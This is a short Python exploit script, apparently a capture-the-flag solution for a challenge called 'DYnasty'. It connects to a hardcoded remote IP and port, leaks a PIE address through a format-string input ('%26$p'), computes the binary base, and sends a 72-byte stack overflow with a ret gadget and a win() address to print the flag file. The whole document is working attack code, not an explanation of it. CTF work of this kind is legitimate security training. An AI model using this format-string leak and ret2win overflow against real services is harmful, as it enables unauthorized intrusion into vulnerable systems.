#!/usr/bin/env python3
# DYnasty - format-string leak of PIE base, then stack overflow into win().
# win() = _Z2pfv @ 0x1169 runs `cat D_A_flag.txt`. 0x10d8 is a ret for alignment.
import re, socket, struct

HOST, PORT = "34.100.195.217", 5000

s = socket.create_connection((HOST, PORT))
s.recv(1024)                       # "Enter input:"
s.sendall(b"%26$p\n")              # leaks .fini_array slot at PIE+0x3da8

resp = b""
while b"again" not in resp:
    resp += s.recv(4096)

leak = int(re.search(rb"0x[0-9a-fA-F]+", resp).group(), 16)
base = leak - 0x3da8
ret  = base + 0x10d8               # stack-align gadget
win  = base + 0x1169               # flag routine

s.sendall(b"A" * 72 + struct.pack("<QQ", ret, win) + b"\n")

while True:
    c = s.recv(4096)
    if not c:
        break
    print(c.decode(errors="replace"), end="")
